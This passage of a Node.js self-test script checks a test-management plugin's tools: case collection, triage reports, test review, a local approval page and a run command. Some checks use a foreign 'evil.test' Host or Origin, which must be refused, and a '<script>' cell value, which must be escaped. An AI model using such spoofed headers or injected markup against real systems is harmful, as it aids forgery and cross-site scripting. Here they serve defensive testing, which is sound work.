  writeFileSync(path.join(D, "cases.md"), casesMd([["F-1", "e2e", "E1", "s", "msg A", "SRS 1", "none", "N"], ["F-2", "e2e", "E1", "s", "msg B", "SRS 1", "none", "N"]]));
  writeFileSync(path.join(D, "e2e.json"), JSON.stringify({ tests: [{ name: "[F-1] a", status: "failed", error: "x" }, { name: "[F-2] b", status: "failed", error: "y" }] }));
  writeFileSync(path.join(D, "triage.md"), "| Case | Test | Verdict | By + date | Reason / source | Action |\n|---|---|---|---|---|---|\n| F-1 | [F-1] a | bug | Tester 2026-11-01 | old | |\n| F-1 | [F-1] a | app-correct | Tester 2026-11-04 | BE right per BA | fix Expected |\n");
  const c = run("core/collect.mjs", ["--cases", path.join(D, "cases.md"), "--out", path.join(D, "results.json"), "--e2e-json", path.join(D, "e2e.json")]);
  const res = existsSync(path.join(D, "results.json")) ? readJson(path.join(D, "results.json")) : {};
  check("collect reads triage.md next to cases.md", (res.triage || []).length === 2, c.all);
  run("core/render-html.mjs", [path.join(D, "results.json"), "--out", path.join(D, "report")]);
  const html = existsSync(path.join(D, "report")) ? readdirSync(path.join(D, "report")).map((f) => readFileSync(path.join(D, "report", f), "utf8")).join("") : "";
  check("report: latest verdict next to the failure, not-reviewed count", /reviewed: <b>app correct — expected to fix<\/b> · Tester 2026-11-04 · BE right per BA → fix Expected/.test(html) && !/bug confirmed/.test(html) && /2 fail \(1 not reviewed\)/.test(html) && /reviewed 1 \/ not reviewed 1/.test(html), html.slice(html.indexOf("Needs attention"), html.indexOf("Needs attention") + 1500));
  const ex = run("core/export-cases.mjs", [path.join(D, "results.json"), "--out", path.join(D, "x")]);
  check("export-cases: verdict in evidence", ex.code === 0, ex.all);
}

// ── cases-summary ─────────────────────────────────────────────────────────────
section("cases-summary");
{
  const D = path.join(T, "csum");
  mkdirSync(D, { recursive: true });
  writeFileSync(path.join(D, "flows.md"), ["# Flows — S", "## Entry points", "| Ref | Kind | Name | file:line | In spec? |", "|---|---|---|---|---|",
    "| E1 | button | Search | a.vue:1 | yes |", "| E2 | button | Export | a.vue:9 | yes |", "| E3 | button | Print | a.vue:12 | no |",
    "## Branches", "| Ref | Under | Condition | Result / error code | file:line | In spec? |", "|---|---|---|---|---|---|",
    "| B1 | E1 | date empty | ERR-1 | a.vue:3 | yes |", "| B2 | E1 | > 3 months | ERR-2 | a.vue:4 | yes |", "| B3 | B2 | exactly 3 months | ok | a.vue:5 | no |", ""].join("\n"));
  writeFileSync(path.join(D, "cases.md"), casesMd([["C-1", "e2e", "E1/B1", "s", "ERR-1", "SRS 1", "none", "N"], ["C-2", "api", "B3", "s", "ok", "SRS 2", "none", "N"], ["C-3", "e2e", "setup", "s", "x", "SRS 3", "none", "Y"]], { extra: "\n## Not covered\n\n| Flow ref | Reason |\n|---|---|\n| E3 | print is out of scope |" }));
  const r = run("core/cases-summary.mjs", [path.join(D, "cases.md")]);
  check("cases-summary: groups branches under their entry point (also nested)", /\| ◐ \| \*\*E1\*\* Search \| 3\/4 \| 2: C-1, C-2 \| e2e 1, api 1 \| B2 \|/.test(r.out), r.all);
  check("cases-summary: gaps = no case and not in Not covered", /\| ✗ \| \*\*E2\*\* Export/.test(r.out) && /\| ✓ \| \*\*E3\*\*[^\n]*\(1 out of scope\)/.test(r.out) && /gaps: 2\*\*/.test(r.out), r.out);
  check("cases-summary: cases without a flow ref listed", /- C-3 — setup/.test(r.out) && /Cases: \*\*3\*\* \(e2e 2, api 1\) · writes data: 1/.test(r.out), r.out);
}

// ── account ───────────────────────────────────────────────────────────────────
section("account");
{
  const home = path.join(os.tmpdir(), `vt-acc-${process.pid}`);
  const f = path.join(home, "acc.sh");
  let r = run("core/account.mjs", [f, "--vars", "APP_USER,APP_PW"]);
  // Windows has no POSIX modes (Node reports 666): check mode 600 only elsewhere, and no "chmod 600" warning on Windows
  const win = process.platform === "win32";
  check("account: creates file (mode 600 on POSIX) with empty exports, exit 1", r.code === 1 && existsSync(f) && (win || (statSync(f).mode & 0o777) === 0o600) && readFileSync(f, "utf8").includes("export APP_PW=\n"), r.all);
  writeFileSync(f, "export APP_USER=alice\nexport APP_PW=\n", { mode: 0o600 });
  r = run("core/account.mjs", [f, "--vars", "APP_USER,APP_PW,APP_X"]);
  check("account: reports empty / missing, never prints values", r.code === 1 && /empty: APP_PW/.test(r.out) && /missing: APP_X/.test(r.out) && !r.all.includes("alice") && !(win && /chmod 600/.test(r.all)), r.all);
  writeFileSync(f, "export APP_USER=alice\nexport APP_PW='p w'\n", { mode: 0o600 });
  r = run("core/account.mjs", [f, "--vars", "APP_USER,APP_PW"]);
  check("account: all set → exit 0", r.code === 0 && !r.all.includes("p w"), r.all);
  check("account: refuses a path inside the current folder", run("core/account.mjs", [path.join(T, "acc.sh"), "--vars", "A"]).code === 2);
  rmSync(home, { recursive: true, force: true });
}

// ── help ──────────────────────────────────────────────────────────────────────
section("review-tests");
{
  w("rt/js/fee.test.js", [
    'import { calcFee, total } from "../src/fee";',
    'import { api } from "../src/api";',
    '/* it("in a comment", () => {}) */',
    'describe("[A-004] group", () => {',
    '  it("inner", () => { expect(calcFee(2)).toBe(3000); });',
    "});",
    'it("[A-001] fee for 10 items", () => { expect(calcFee(10)).toBe(15000); });',
    'it("recomputed", () => { expect(calcFee(5)).toBe(calcFee(5)); });',
    'it("via import", () => { const r = total(3); expect(r).toBe(calcFee(3) * 1); });',
    'it("weak", () => { expect(calcFee(1)).toBeDefined(); });',
    'it("calls", () => { expect(api.post).toHaveBeenCalledWith("/x"); });',
    'it("none", () => { calcFee(1); });',
    'it.skip("[A-002] later", () => { expect(calcFee(0)).toBe(0); });',
    'it("swallow", () => { try { expect(calcFee(-1)).toBe(0); } catch (e) { console.log(e); } });',
    'it("[A-003] via helper", () => { assertFee(1, 2); });',
    'test("[X-9] stray", async () => { await expect(page.getByText("ok")).toBeVisible(); });',
    "",
  ].join("\n"));
  w("rt/js/api.test.js", 'jest.mock("../src/api");\nit("[A-005] mocked", () => { expect(get(1)).toBe(2); });\n');
  w("rt/java/FeeServiceTest.java", [
    "class FeeServiceTest {",
    "  @Mock FeeService feeService;",
    '  @Test @DisplayName("[B-001] fee 10") void fee10() { assertEquals(15000, service.calc(10)); }',
    "  @Test void ORD_031_dup() { assertEquals(service.calc(2), service.calc(2)); }",
    "  @Test void notNull() { assertNotNull(service.calc(1)); }",
    "  @Test void calls() { verify(repo).save(any()); }",
    "  @Disabled @Test void off() { assertEquals(1, service.calc(0)); }",
    "  @Test(expected = IllegalArgumentException.class) public void neg() { service.calc(-1); }",
    '  @Test void tryFail() { try { service.calc(-1); fail("x"); } catch (IllegalArgumentException e) { } }',
    "  @Test void ok() throws Exception { mvc.perform(get(\"/x\")).andExpect(status().isOk()); }",
    "}",
    "",
  ].join("\n"));
  w("rt/notes.py", "def test_x(): pass\n");
  const cases = w("rt/cases.md", casesMd([
    ["A-001", "ut", "B1", "fee(10)", "15000", "SRS 1", "none needed", "N"],
    ["A-004", "ut", "B1", "fee(2)", "3000", "SRS 1", "none needed", "N"],
    ["A-007", "ut", "B2", "fee(0)", "0", "SRS 2", "none needed", "N"],
    ["ORD-031 / ORD_031", "ut", "B3", "dup", "ERR-102", "SRS 3", "none needed", "N"],
    ["B-001", "ut", "B4", "fee(10)", "15000", "SRS 4", "none needed", "N"],
  ]));
  const out = path.join(T, "rt/out/existing-tests.md");
  const r = run("core/review-tests.mjs", ["rt/js", "rt/java", "rt/notes.py", "--cases", cases, "--out", out]);
  const md = existsSync(out) ? readFileSync(out, "utf8") : "";
  const row = (name) => md.split("\n").find((l) => l.startsWith("| T") && l.split("|")[2]?.trim() === name) || "";
  check("review-tests: errors → exit 1, summary line", r.code === 1 && /3 files, 20 tests/.test(r.out), r.all);
  check("review-tests: test inside a comment is not counted, describe tag inherited", !md.includes("in a comment") && /\| \[A-004\] group › inner \|.*\| A-004 \|/.test(md), md);
  check("review-tests: tagged value check has no finding", /\| \[A-001\] fee for 10 items \|[^|]*\| A-001 \| ✓ toBe\(15000\) \| — \| A-001 \|/.test(md), row("[A-001] fee for 10 items"));
  check("review-tests: tautology (same call, imported subject)", /error tautology/.test(row("recomputed")) && /computed by calcFee from the code under test/.test(row("via import")), md);
  check("review-tests: weak / calls-only / no-assert / swallowed / skipped", /warn weak-assert/.test(row("weak")) && /warn calls-only/.test(row("calls")) && /error no-assert/.test(row("none")) && /error swallowed/.test(row("swallow")) && /warn skipped/.test(row("[A-002] later")), md);
  check("review-tests: assertion helper is info, not no-assert", /info via-helper: .*assertFee/.test(row("[A-003] via helper")) && !/no-assert/.test(row("[A-003] via helper")), row("[A-003] via helper"));
  check("review-tests: mocked subject reported once per file", (r.out.match(/mocked-subject/g) || []).length === 2 && /api\.test\.js:1 .*\.\.\/src\/api/.test(r.out) && /FeeServiceTest\.java:2 .*FeeService/.test(r.out) && !/mocked-subject/.test(row("[A-001] fee for 10 items")), r.out);
  check("review-tests: Java weak / calls / tautology / skipped / expected-exception", /weak-assert/.test(row("notNull")) && /FeeServiceTest\.java:\d+ \|.*calls-only/.test(md.split("\n").filter((l) => l.includes("| calls |"))[1] || "") &&/tautology/.test(row("ORD_031_dup")) && /skipped/.test(row("off")) && /\| — \|/.test(row("neg")) && /\| — \|/.test(row("tryFail")) && /weak-assert/.test(row("ok")), md);
  check("review-tests: Java method-name alias maps to case", /\| ORD_031_dup \|.*\| ORD-031 \|/.test(md), row("ORD_031_dup"));
  check("review-tests: cases without a test, tags not in cases.md, unsupported files", /## Cases without a tagged test[\s\S]*\| A-007 \|/.test(md) && /`X-9`/.test(md) && /`A-005`/.test(md) && /notes\.py — language not supported/.test(md), md);
  const clean = w("rt/clean/sum.test.js", 'it("[S-1] sums", () => { expect(sum(1, 2)).toBe(3); });\n');
  const r2 = run("core/review-tests.mjs", [clean]);
  check("review-tests: clean file exits 0 without --out", r2.code === 0 && /1 files, 1 tests, 0 errors/.test(r2.out), r2.all);
  check("review-tests: no args → exit 2", run("core/review-tests.mjs", []).code === 2);
}

// ── cases-page (step 5 page) ──────────────────────────────────────────────────
section("cases-page");
{
  const { start, setApproval } = await import(pathToFileURL(path.join(PLUGIN, "core/cases-page.mjs")).href);
  const { setSource, addNotCovered } = await import(pathToFileURL(path.join(PLUGIN, "core/cases-fix.mjs")).href);
  const flows = ["# Flows — S", "## Entry points", "| Ref | Kind | Name | file:line | In spec? |", "|---|---|---|---|---|",
    "| E1 | button | Save | a.vue:1 | yes |", "| E2 | button | Export | a.vue:9 | yes |",
    "## Branches", "| Ref | Under | Condition | Result / error code | file:line | In spec? |", "|---|---|---|---|---|---|",
    "| B1 | E1 | name empty | ERR-1 | a.vue:3 | yes |", ""].join("\n");
  const rows = [["P-1", "e2e", "E1/B1 name empty", "Save with empty name", "ERR-1 shown", "SRS.xlsx › Screen!E2", "none: empty form", "N"]];
  const mk = (name, caseRows, opts = {}) => {
    const D = path.join(T, "cpage", name);
    mkdirSync(D, { recursive: true });
    writeFileSync(path.join(D, "flows.md"), flows);
    writeFileSync(path.join(D, "cases.md"), casesMd(caseRows, { approved: false, ...opts }));
    return path.join(D, "cases.md");
  };
  const fixed = { open: () => {}, port: 0, today: () => "2026-12-01" };
  const post = (url, body, headers = {}) => fetch(`${url}approve`, { method: "POST", headers: { "content-type": "application/json", ...headers }, body: JSON.stringify(body) });

  // a gap (E2 has no case) and the page
  let f = mk("gap", rows);
  let s = await start(f, fixed);
  let html = await (await fetch(s.url)).text();
  check("cases-page: GET / lists scope, case, gap; Approve locked", /Cases/.test(html) && /demo/.test(html) && /P-1/.test(html) && /id="gap-E2"/.test(html) && /<button[^>]*id="approve"[^>]*disabled/.test(html), html.slice(0, 400));
  const sha = /data-sha="([0-9a-f]+)"/.exec(html)?.[1];
  let before = readFileSync(f, "utf8");
  let r = await post(s.url, { name: "Tester", sha });
  let jr = await r.json();
  check("cases-page: POST with a gap → 400, nothing written", r.status === 400 && jr.reasons.some((x) => /gap/.test(x)) && readFileSync(f, "utf8") === before && !existsSync(`${f}.bak`), JSON.stringify(jr));
  // fetch() may not let a Host header through: raw request
  r = await new Promise((ok) => http.get(s.url, { headers: { host: "evil.test" } }, (res) => { res.resume(); ok({ status: res.statusCode }); }).on("error", () => ok({ status: 0 })));
  check("cases-page: foreign Host → 403", r.status === 403, r.status);
  r = await post(s.url, { name: "Tester", sha }, { origin: "http://evil.test" });
  check("cases-page: foreign Origin → 403", r.status === 403, r.status);
  await s.close();

  // an assumption case
  f = mk("assume", [...rows, ["P-2", "ut", "E2 Export", "export()", "file written", "assumption", "none: pure", "N"]]);
  s = await start(f, fixed);
  html = await (await fetch(s.url)).text();
  r = await post(s.url, { name: "Tester", sha: /data-sha="([0-9a-f]+)"/.exec(html)?.[1] });
  jr = await r.json();
  check("cases-page: lint warnings listed on the page", /\d+ warning\(s\)[^<]*<\/summary><ul>(<li>[^<]*<\/li>)*<li>case P-2: assumption/.test(html), "");
  check("cases-page: POST with an assumption case → 400", r.status === 400 && jr.reasons.some((x) => /assumption/.test(x)), JSON.stringify(jr));
  await s.close();

  // clean: approve writes only the header line, keeps a .bak
  const clean = [...rows, ["P-2", "ut", "E2 Export", "export() with <script>x</script>", "a<br>b", "SRS.xlsx › Screen!E9", "none: pure", "N"]];
  f = mk("clean", clean);
  s = await start(f, fixed);
  html = await (await fetch(s.url)).text();
  check("cases-page: cell HTML escaped, <br> kept", /&lt;script&gt;x&lt;\/script&gt;/.test(html) && !/<script>x<\/script>/.test(html) && /a<br>b/.test(html), "");
  check("cases-page: vuong-test brand (tab icon, header, footer logo) and dark theme", /<link rel="icon"/.test(html) && /class="brand"[^]*vuong-test/.test(html) && /vuong-test · by Vuong Pham/.test(html) && /prefers-color-scheme: dark/.test(html), "");
  check("cases-page: ready → action block says so", /Ready to approve/.test(html), "");
  check("cases-page: clean file → Approve enabled", /<button[^>]*id="approve"/.test(html) && !/<button[^>]*id="approve"[^>]*disabled/.test(html), "");
  const cleanSha = /data-sha="([0-9a-f]+)"/.exec(html)?.[1];
  r = await post(s.url, { name: "pending", sha: cleanSha });
  check("cases-page: name 'pending' → 400", r.status === 400, r.status);
  before = readFileSync(f, "utf8");
  r = await post(s.url, { name: "Tester", sha: "0".repeat(64) });
  check("cases-page: stale sha → 409, nothing written", r.status === 409 && readFileSync(f, "utf8") === before, r.status);
  r = await post(s.url, { name: "Tester", sha: cleanSha });
  jr = await r.json();
  const after = readFileSync(f, "utf8");
  const changed = before.split("\n").filter((l, i) => l !== after.split("\n")[i]);
  check("cases-page: approve → 200, header approved, .bak = old text, one line changed",
    r.status === 200 && /- Approved by: Tester\s+·\s+Date: 2026-12-01/.test(after) && readFileSync(`${f}.bak`, "utf8") === before && changed.length === 1 && before.split("\n").length === after.split("\n").length, JSON.stringify(jr) + after);
  html = await (await fetch(s.url)).text();
  check("cases-page: approved → shows who, no Approve button", /Approved by Tester on 2026-12-01/.test(html) && !/id="approve"/.test(html), "");
  await s.close();

  // header line missing → inserted after the header block, table intact
  const noHeader = casesMd(clean, { approved: false }).replace(/- Approved by:.*\n/, "");
  const out = setApproval(noHeader, "Tester", "2026-12-01");
  check("cases-page: setApproval inserts a missing header line", /- Environment: local[^\n]*\n- Approved by: Tester   ·   Date: 2026-12-01\n/.test(out) && out.includes("| P-2 |"), out.slice(0, 300));

  // review fixes
  {
    let approvedCalls = 0;
    const g = mk("fix", clean);
    writeFileSync(g, readFileSync(g, "utf8").replace("# Cases — demo\n", "# Cases — demo\n- Scope: demo scope · layers ut, e2e\n"));
    const s2 = await start(g, { ...fixed, onApproved: () => approvedCalls++ });
    let h = await (await fetch(s2.url)).text();
    check("cases-page: Scope shown in the header table", /Scope: demo scope/.test(h), "");
    const sh = /data-sha="([0-9a-f]+)"/.exec(h)?.[1];
    let rr = await post(s2.url, { name: "Bob · Date: 1999-01-01", sha: sh });
    check("cases-page: name with · → 400 (cannot fake the date)", rr.status === 400, rr.status);
    rr = await post(s2.url, { name: 12345, sha: sh });
    check("cases-page: name not a string → 400, nothing written", rr.status === 400 && !existsSync(`${g}.bak`), rr.status);
    rr = await post(s2.url, { name: "Tester", sha: sh });
    check("cases-page: onApproved called once after a save", rr.status === 200 && approvedCalls === 1, approvedCalls);
    h = await (await fetch(s2.url)).text();
    check("cases-page: filters still work on an approved page", /function filter/.test(h) && !/id="approve"/.test(h), "");
    await s2.close();
  }
  check("cases-page: CRLF file stays CRLF", (() => {
    const crlf = casesMd(clean, { approved: false }).replace(/\n/g, "\r\n");
    const o = setApproval(crlf, "Tester", "2026-12-01");
    return !/[^\r]\n/.test(o) && /Approved by: Tester   ·   Date: 2026-12-01\r\n/.test(o);
  })());
  check("cases-page: CRLF file without the line → inserted with CRLF", (() => {
    const crlf = casesMd(clean, { approved: false }).replace(/- Approved by:.*\n/, "").replace(/\n/g, "\r\n");
    return !/[^\r]\n/.test(setApproval(crlf, "Tester", "2026-12-01"));
  })());

  // fixes from the page: gap → Not covered, assumption → source / BLOCKED
  {
    const fx = mk("fixes", [...rows, ["P-2", "ut", "E1 Save", "export()", "file written", "assumption", "none: pure", "N"]]);
    writeFileSync(path.join(path.dirname(fx), "spec-sources.md"), ["# Sources", "", "| # | Source | Kind | Location (file / sheet / cell) | Version | Covers |", "|---|---|---|---|---|---|", "| S1 | SRS | spec | docs/SRS.xlsx › Screen | 2026-11-01 | all |", ""].join("\n"));
    mkdirSync(path.join(path.dirname(fx), "docs"), { recursive: true });
    writeFileSync(path.join(path.dirname(fx), "docs/SRS.xlsx"), "x");
    writeFileSync(path.join(path.dirname(fx), "test.config.json"), "{}");
    const s3 = await start(fx, fixed);
    const page = async () => { const h = await (await fetch(s3.url)).text(); return { h, sha: /data-sha="([0-9a-f]+)"/.exec(h)?.[1] }; };
    const pf = (body) => fetch(`${s3.url}fix`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
    let { h, sha } = await page();
    check("cases-page: fix buttons on a gap and an assumption", /data-kind="not-covered" data-target="E2"/.test(h) && /data-kind="source" data-target="P-2"/.test(h) && /data-kind="blocked" data-target="P-2"/.test(h), "");
    check("cases-page: Source file is a copy-path button with the absolute path from spec-sources.md", new RegExp(`class="src" data-path="${path.join(path.dirname(fx), "docs/SRS.xlsx").replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}"`).test(h), /class="src"[^>]*>/.exec(h)?.[0]);
    check("cases-page: filtered-out rows really hide ([hidden] wins over display:grid)", /\[hidden\]\{display:none!important\}/.test(h) && /\.case\{[^}]*display:grid|\.lhead,\.case\{display:grid/.test(h), "");
  check("cases-page: Steps / Expected column header", /class="lhead"><span>Case<\/span><span>Steps<\/span><span>Expected<\/span>/.test(h), "");
    let r = await pf({ sha, kind: "not-covered", target: "E2", value: "a|b" });
    check("cases-page: fix with | in the value → 400", r.status === 400, r.status);
    r = await pf({ sha, kind: "not-covered", target: "E1", value: "x" });
    check("cases-page: fix of a ref that is not a gap → 400", r.status === 400, r.status);
    r = await pf({ sha, kind: "source", target: "P-2", value: "assumption again" });
    check("cases-page: source that is an assumption → 400", r.status === 400, r.status);
    r = await pf({ sha, kind: "not-covered", target: "E2", value: "export is tested in another ticket" });
    check("cases-page: gap → Not covered row written", r.status === 200 && /\| E2 \| export is tested in another ticket \|/.test(readFileSync(fx, "utf8")), await r.text());
    r = await pf({ sha, kind: "blocked", target: "P-2", value: "waiting BA Q3" });
    check("cases-page: old sha on fix → 409", r.status === 409, r.status);
    ({ h, sha } = await page());
    r = await pf({ sha, kind: "blocked", target: "P-2", value: "waiting BA Q3" });
    const after = readFileSync(fx, "utf8");
    check("cases-page: assumption → BLOCKED, only its Source cell changed", r.status === 200 && /\| P-2 \| ut \| E1 Save \| export\(\) \| file written \| assumption — BLOCKED: waiting BA Q3 \| none: pure \| N \|/.test(after), after);
    ({ h } = await page());
    check("cases-page: all fixed → Ready to approve; BLOCKED tag shown", /Ready to approve/.test(h) && /tag blocked">BLOCKED/.test(h), "");
    await s3.close();
  }
  check("cases-fix: setSource keeps CRLF and other rows", (() => {
    const md = casesMd(clean, { approved: false }).replace(/\n/g, "\r\n");
    const o = setSource(md, "P-2", "SRS.xlsx › A1");
    return !/[^\r]\n/.test(o) && o.includes("| P-1 |") && /\| P-2 \|[^\r]*\| SRS\.xlsx › A1 \|/.test(o);
  })());
  check("cases-fix: addNotCovered creates the section when missing", /## Not covered\n\n\| Flow ref \| Reason \|\n\|---\|---\|\n\| B9 \| why \|/.test(addNotCovered(casesMd(clean), "B9", "why")));

  // no flows.md → page says so, gaps not checked
  f = mk("noflows", clean);
  rmSync(path.join(path.dirname(f), "flows.md"));
  s = await start(f, fixed);
  html = await (await fetch(s.url)).text();
  check("cases-page: no flows.md → said on the page", /flows\.md not found/.test(html), "");
  const areaOpt = /data-f="area" data-v="([^"]+)"/.exec(html)?.[1];
  const areaAttr = /data-area="([^"]*)"/.exec(html)?.[1];
  check("cases-page: area filter value is one whole token of data-area (Flow cells have spaces)", !!areaOpt && areaOpt.includes(" ") && areaAttr.split("|").includes(areaOpt) && /dataset\.area\.split\("\|"\)/.test(html), `${areaOpt} / ${areaAttr}`);
  await s.close();

  // the gate lints with design-data too (same as lint-cases.mjs): a UI ID that is not in the design blocks Approve
  const nd = (id, kind) => ({ id, kind, status: "official", parent: null, name: id, figma: null, box: { x: 0, y: 0, w: 10, h: 10 } });
  w("cpage/ui/test.config.json", "{}");
  j("cpage/ui/design/design-data.json", { schemaVersion: 1, project: "demo", generatedAt: "2026-12-02", components: [], screens: [{ code: "AUTH-01-M", name: "Login", scr: "S1", source: "build", sections: [], loops: [], size: { w: 390, h: 800 }, image: "AUTH-01-M.png", nodes: [nd("AUTH-01-M", "screen")] }] });
  const UIW = path.join(T, "cpage/ui/W");
  mkdirSync(UIW, { recursive: true });
  writeFileSync(path.join(UIW, "flows.md"), flows);
  const uiCases = path.join(UIW, "cases.md");
  writeFileSync(uiCases, casesMd([["TC-AUTH-01-M-01", "e2e", "E1/B1 name empty", "Save with empty name", "ERR-1 shown", "SRS.xlsx › Screen!E2", "none: empty form", "N", "AUTH-01-M-ZZ-09"], ["TC-AUTH-01-M-02", "e2e", "E2 Export", "export", "file written", "SRS.xlsx › Screen!E3", "none: form", "N", ""]], { approved: false }).replace("| Writes |\n|---|---|---|---|---|---|---|---|", "| Writes | UI |\n|---|---|---|---|---|---|---|---|---|"));
  s = await start(uiCases, fixed);
  html = await (await fetch(s.url)).text();
  const shaUi = /data-sha="([0-9a-f]+)"/.exec(html)?.[1];
  r = await post(s.url, { name: "Tester", sha: shaUi });
  jr = await r.json();
  check("cases-page: gate reports the UI ID error and the empty UI of a frame case → 400", r.status === 400 && jr.reasons.some((x) => /UI "AUTH-01-M-ZZ-09" is not in design-data/.test(x)) && jr.reasons.some((x) => /TC-AUTH-01-M-02: UI empty/.test(x)), JSON.stringify(jr));
  await s.close();
}

section("collect: BLOCKED at approval");
{
  const f = w("cb/cases.md", casesMd([["B-1", "ut", "E1", "f()", "1", "assumption — BLOCKED: waiting BA Q3", "none: pure", "N"], ["B-2", "ut", "E1", "g()", "2", "SRS 1", "none: pure", "N"]], { extra: "" }));
  const out = path.join(T, "cb/results.json");
  const r = run("core/collect.mjs", ["--cases", f, "--out", out]);
  const R = r.code === 0 ? readJson(out) : { cases: [], tests: [] };
  const bt = R.tests.find((t) => t.ids.includes("B-1"));
  check("collect: assumption case marked BLOCKED with no test → blocked with its reason", bt?.status === "blocked" && /waiting BA Q3/.test(bt.note) && !R.tests.some((t) => t.ids.includes("B-2")), r.all);
}

section("help");
{
  const h = run("core/help.mjs");
  const missing = ["core", "kit"].flatMap((d) => readdirSync(path.join(PLUGIN, d)).filter((f) => /\.(mjs|cjs)$/.test(f)).map((f) => f.replace(/\.(mjs|cjs)$/, "")))
    .filter((n) => !h.out.includes(n));
  check("help lists every core/ and kit/ script", h.code === 0 && !missing.length, `missing: ${missing.join(", ")}`);
  const f = run("core/help.mjs", ["api"]);
  check("help <word> filters", /api-kit/.test(f.out) && !/read-spec/.test(f.out), f.out);
  check("commands/help.md runs core/help.mjs", /core\/help\.mjs/.test(readFileSync(path.join(PLUGIN, "commands/help.md"), "utf8")));
}

// ── run (step 7 in one command) ───────────────────────────────────────────────
section("run");
{
  const R = path.join(T, "runrepo");
  const port = 41000 + Math.floor(Math.random() * 2000);
  const url = `http://127.0.0.1:${port}/`;
  w("runrepo/test-work/S1/cases.md", casesMd([
    ["S1-U01", "ut", "F1", "call f", "returns 1", "spec.xlsx › A1", "-", "N"],
    ["S1-A01", "api", "F1", "GET /", "200", "spec.xlsx › A2", "-", "N"],
  ]));
  w("runrepo/test-work/S1/diff.md", "# Diff\n");
  w("runrepo/srv.js", `require("http").createServer((q, s) => s.end("ok")).listen(${port});\n`);
  const jestOut = (id, status) => ({ testResults: [{ name: "x.test.js", assertionResults: [{ title: `[${id}] t`, fullName: `[${id}] t`, status, ancestorTitles: [] }] }] });
  w("runrepo/ut.js", `require("fs").mkdirSync("out", { recursive: true }); require("fs").writeFileSync("out/ut-" + process.argv[2] + ".json", ${JSON.stringify(JSON.stringify(jestOut("S1-U01", "passed")))}); process.exit(1);\n`);
  // passes only while the server answers: proves it was started before this stack
  w("runrepo/api.js", `fetch(${JSON.stringify(url)}).then(() => { require("fs").mkdirSync("out", { recursive: true }); require("fs").writeFileSync("out/api.json", ${JSON.stringify(JSON.stringify(jestOut("S1-A01", "passed")))}); }, () => process.exit(3));\n`);
  j("runrepo/test.config.json", {
    workDir: "test-work",
    stacks: [
      { id: "ut", stack: "jest", dir: ".", run: "node ut.js <scope>", results: { "jest-json": "out/ut-<scope>.json" }, server: false },
      { id: "api", stack: "jest", dir: ".", run: "node api.js", results: { "jest-json": "out/api.json" } },
      { id: "none", stack: "jest", dir: ".", run: "node -e 0", results: { "jest-json": "out/none.json" } },
    ],
    environments: { local: { baseUrl: url, server: { start: "node srv.js", ready: url } } },
  });
  const d = run("core/run.mjs", ["S1", "--dry"], { cwd: R });
  check("run --dry: plan with <scope> replaced, server marked, nothing run", d.code === 0 && /ut: \(\.\) node ut\.js S1\b/.test(d.out) && /api: \(\.\) node api\.js \[server\]/.test(d.out) && /--jest-json out[\\/]ut-S1\.json/.test(d.out) && !existsSync(path.join(R, "out")), d.all);
  w("runrepo/out/none.json", JSON.stringify(jestOut("S1-U01", "failed"))); // stale: must not be collected
  const r = run("core/run.mjs", ["S1"], { cwd: R });
  const res = existsSync(path.join(R, "test-work/S1/results.json")) ? readJson(path.join(R, "test-work/S1/results.json")) : { tests: [] };
  const st = (id) => res.tests.filter((t) => t.ids.includes(id)).map((t) => t.status).join(",");
  check("run: stacks run, server up for api only, failing exit is a result", st("S1-U01") === "passed" && st("S1-A01") === "passed", r.all);
  check("run: stale results deleted; stack without results → exit 1, still reported", r.code === 1 && /none: exit 0 .*NO RESULTS FILE/.test(r.out) && existsSync(path.join(R, "test-work/S1/report/index.html")), r.all);
  const after = await fetch(url).then(() => true, () => false);
  check("run: server stopped at the end", !after);
  const { spawn } = await import("node:child_process");
  const other = spawn(process.execPath, [path.join(R, "srv.js")], { stdio: "ignore" });
  for (let i = 0; i < 40 && !(await fetch(url).then(() => true, () => false)); i++) await new Promise((ok) => setTimeout(ok, 100));
  const busy = run("core/run.mjs", ["S1", "--only", "api"], { cwd: R });
  other.kill();
  check("run: refuses when something already answers on ready (data not known clean)", busy.code === 1 && /already answers/.test(busy.all), busy.all);
  check("run: unknown argument → exit 2", run("core/run.mjs", ["S1", "--bogus"], { cwd: R }).code === 2);
  const LOCK = path.join(R, "test-work/_out/run.lock");
  check("run: lock released at the end", !existsSync(LOCK));
  w("runrepo/test-work/_out/run.lock", "999999 S1 old"); // dead owner
  const stale = run("core/run.mjs", ["S1", "--only", "api"], { cwd: R });
  check("run: a dead owner's lock is taken over", stale.code === 0 && !/waiting/.test(stale.out) && !existsSync(LOCK), stale.all);
  const cfg2 = readJson(path.join(R, "test.config.json"));
  cfg2.environments.local.server.lockWaitSec = 1;
  j("runrepo/test.config.wait.json", cfg2);
  w("runrepo/test-work/_out/run.lock", `${process.pid} S1 live`); // live owner: this selftest
  const wait = run("core/run.mjs", ["S1", "--only", "api", "--config", "test.config.wait.json"], { cwd: R });
  check("run: a live owner's lock → waits, then gives up (lock kept)", wait.code === 1 && /waiting for it to finish/.test(wait.out) && /waited/.test(wait.all) && existsSync(LOCK), wait.all);
  rmSync(LOCK);
  const utOnly = run("core/run.mjs", ["S1", "--only", "ut"], { cwd: R });
  check("run: stacks without the server take no lock", utOnly.code === 0 && !existsSync(LOCK), utOnly.all);
  // server.portEnv: own server on a free port (env var set, BASE_URL rewritten), a held lock is not waited for
  w("runrepo/srvp.js", `require("http").createServer((q, s) => s.end("ok")).listen(+process.env.PORT);\n`);
  w("runrepo/apip.js", `const u = process.env.BASE_URL; fetch(u).then(() => { require("fs").mkdirSync("out", { recursive: true }); require("fs").writeFileSync("out/api.json", ${JSON.stringify(JSON.stringify(jestOut("S1-A01", "passed")))}); console.log("BASE " + u); }, () => process.exit(3));\n`);
  const cfgP = readJson(path.join(R, "test.config.json"));
  cfgP.stacks = cfgP.stacks.map((s) => (s.id === "api" ? { ...s, run: "node apip.js" } : s));
  cfgP.environments.local.server = { start: "node srvp.js", ready: url, portEnv: "PORT", lockWaitSec: 1 };
  j("runrepo/test.config.port.json", cfgP);
  w("runrepo/test-work/_out/run.lock", `${process.pid} S1 live`);
  const own = run("core/run.mjs", ["S1", "--only", "api", "--config", "test.config.port.json"], { cwd: R });
  const ownPort = (own.out.match(/BASE http:\/\/127\.0\.0\.1:(\d+)\//) || [])[1];
